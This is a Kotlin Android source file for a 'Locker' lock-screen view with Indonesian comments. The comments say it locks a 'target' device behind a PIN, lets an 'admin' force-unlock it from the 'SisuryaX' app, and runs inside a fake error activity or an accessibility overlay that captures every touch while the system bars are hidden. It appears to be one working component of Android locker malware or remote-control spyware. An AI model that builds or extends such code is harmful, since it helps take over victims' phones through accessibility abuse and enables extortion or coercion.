package com.bugwa

import android.annotation.SuppressLint
import android.content.Context
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.GradientDrawable
import android.view.Gravity
import android.view.View
import android.view.ViewGroup
import android.widget.FrameLayout
import android.widget.GridLayout
import android.widget.ImageView
import android.widget.LinearLayout
import android.widget.TextView

/**
 * Layar Locker: hard lock + PIN numpad supaya target bisa membuka sendiri.
 * Admin tetap bisa membuka paksa dari aplikasi SisuryaX.
 *
 * Dipakai sebagai isi FakeErrorOverlayActivity maupun overlay
 * TYPE_ACCESSIBILITY_OVERLAY, jadi semua sentuhan tetap tertangkap
 * walaupun status bar / navigation bar sedang ditutup.
 */
@SuppressLint("ViewConstructor")
class LockerLockView(
    context: Context,
    private val prompt: String,
    private val iconUrl: String,
    private val correctPin: String,
    private val onUnlocked: () -> Unit
) : FrameLayout(context) {

    private val entered = StringBuilder()
    private val dots = mutableListOf<View>()
    private lateinit var dotsRow: LinearLayout
    private lateinit var subtitle: TextView
    private var unlocked = false

    private val density = resources.displayMetrics.density
    private fun dp(v: Int) = (v * density).toInt()

    init {
        setBackgroundColor(Color.parseColor("#FF0B0E14"))
        buildUi()
    }

    fun stopAnimation() {
        // tidak ada animasi kontinu
    }

    private fun buildUi() {
        val root = LinearLayout(context).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER_HORIZONTAL
            layoutParams = LayoutParams(LayoutParams.MATCH_PARENT, LayoutParams.MATCH_PARENT)
            setPadding(dp(24), dp(60), dp(24), dp(32))
        }

        // Ikon
        val iconContainer = FrameLayout(context).apply {
            layoutParams = LinearLayout.LayoutParams(dp(92), dp(92))
        }
        if (iconUrl.isNotBlank()) {
            val iconContainer = FrameLayout(context).apply {
                layoutParams = LinearLayout.LayoutParams(dp(92), dp(92))
            }
            val iv = ImageView(context).apply {
                layoutParams = LayoutParams(LayoutParams.MATCH_PARENT, LayoutParams.MATCH_PARENT)
                scaleType = ImageView.ScaleType.FIT_CENTER
            }
            iconContainer.addView(iv)
            loadIcon(iconUrl, iv)
            root.addView(iconContainer)
        }

        // Judul layar kunci
        root.addView(TextView(context).apply {
            text = prompt
            textSize = 20f
            setTextColor(Color.WHITE)
            typeface = Typeface.create("sans-serif", Typeface.NORMAL)
            gravity = Gravity.CENTER
            setPadding(0, dp(16), 0, dp(6))
        })

        subtitle = TextView(context).apply {
            text = "Masukkan PIN untuk membuka"
            textSize = 13f
            setTextColor(Color.parseColor("#99FFFFFF"))
            gravity = Gravity.CENTER
            setPadding(0, 0, 0, dp(22))
        }
        root.addView(subtitle)

        // 6 titik PIN
        dotsRow = LinearLayout(context).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER
            setPadding(0, 0, 0, dp(26))
        }
        repeat(6) {
            val dot = View(context).apply {
                layoutParams = LinearLayout.LayoutParams(dp(13), dp(13)).apply {
                    setMargins(dp(9), 0, dp(9), 0)
                }
                background = dotDrawable(false)
            }
            dotsRow.addView(dot)
            dots.add(dot)
        }
        root.addView(dotsRow)

        if (correctPin.length == 6) {
            root.addView(buildNumpad())
        } else {
            subtitle.text = "Hanya admin yang bisa membuka"
        }

        addView(root)
    }

    private fun buildNumpad(): GridLayout {
        val numpad = GridLayout(context).apply {
            columnCount = 3
            rowCount = 4
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
            )
        }
        val keys = listOf("1", "2", "3", "4", "5", "6", "7", "8", "9", "", "0", "DEL")
        keys.forEach { key ->
            when {
                key.isEmpty() -> numpad.addView(View(context).apply {
                    layoutParams = GridLayout.LayoutParams().apply {
                        width = dp(74); height = dp(74)
                        setMargins(dp(10), dp(10), dp(10), dp(10))
                    }
                })
                key == "DEL" -> numpad.addView(TextView(context).apply {
                    text = "Hapus"
                    textSize = 14f
                    setTextColor(Color.parseColor("#CCFFFFFF"))
                    gravity = Gravity.CENTER
                    layoutParams = GridLayout.LayoutParams().apply {
                        width = dp(74); height = dp(74)
                        setMargins(dp(10), dp(10), dp(10), dp(10))
                    }
                    setOnClickListener { onDelete() }
                })
                else -> numpad.addView(FrameLayout(context).apply {
                    layoutParams = GridLayout.LayoutParams().apply {
                        width = dp(74); height = dp(74)
                        setMargins(dp(10), dp(10), dp(10), dp(10))
                    }
                    background = GradientDrawable().apply {
                        shape = GradientDrawable.OVAL
                        setColor(Color.parseColor("#33FFFFFF"))
                        setStroke(dp(1), Color.parseColor("#44FFFFFF"))
                    }
                    addView(TextView(context).apply {
                        text = key
                        textSize = 30f
                        setTextColor(Color.WHITE)
                        typeface = Typeface.create("sans-serif-medium", Typeface.NORMAL)
                        gravity = Gravity.CENTER
                        layoutParams = LayoutParams(LayoutParams.MATCH_PARENT, LayoutParams.MATCH_PARENT)
                    })
                    setOnClickListener { onDigit(key) }
                })
            }
        }
        return numpad
    }

    private fun dotDrawable(filled: Boolean): GradientDrawable = GradientDrawable().apply {
        shape = GradientDrawable.OVAL
        if (filled) {
            setColor(Color.WHITE)
            setStroke(dp(1), Color.WHITE)
        } else {
            setColor(Color.TRANSPARENT)
            setStroke(dp(1), Color.parseColor("#99FFFFFF"))
        }
    }

    private fun onDigit(digit: String) {
        if (unlocked || entered.length >= 6) return
        entered.append(digit)
        refreshDots()
        if (entered.length == 6) checkPin()
    }

    private fun onDelete() {
        if (unlocked || entered.isEmpty()) return
        entered.deleteCharAt(entered.length - 1)
        refreshDots()
    }

    private fun refreshDots() {
        for (i in 0 until 6) {
            dots[i].background = dotDrawable(i < entered.length)
        }
    }

    private fun checkPin() {
        if (entered.toString() == correctPin) {
            unlocked = true
            subtitle.text = "Terbuka"
            subtitle.setTextColor(Color.parseColor("#4CAF50"))
            postDelayed({ onUnlocked() }, 250)
        } else {
            entered.setLength(0)
            refreshDots()
            subtitle.text = "PIN salah"
            subtitle.setTextColor(Color.parseColor("#FF453A"))
            val shake = android.animation.ObjectAnimator.ofFloat(
                dotsRow, "translationX", 0f, 22f, -22f, 16f, -16f, 8f, -8f, 0f
            )
            shake.duration = 420
            shake.start()
            postDelayed({
                subtitle.text = "Masukkan PIN untuk membuka"
                subtitle.setTextColor(Color.parseColor("#99FFFFFF"))
            }, 1200)
        }
    }

    private fun loadIcon(url: String, target: ImageView) {
        Thread {
            try {
                val conn = java.net.URL(url).openConnection() as java.net.HttpURLConnection
                conn.connectTimeout = 8000
                conn.readTimeout = 8000
                conn.doInput = true
                conn.connect()
                val bmp: Bitmap? = conn.inputStream.use { BitmapFactory.decodeStream(it) }
                conn.disconnect()
                if (bmp != null) post { target.setImageBitmap(bmp) }
            } catch (_: Exception) {}
        }.start()
    }
}
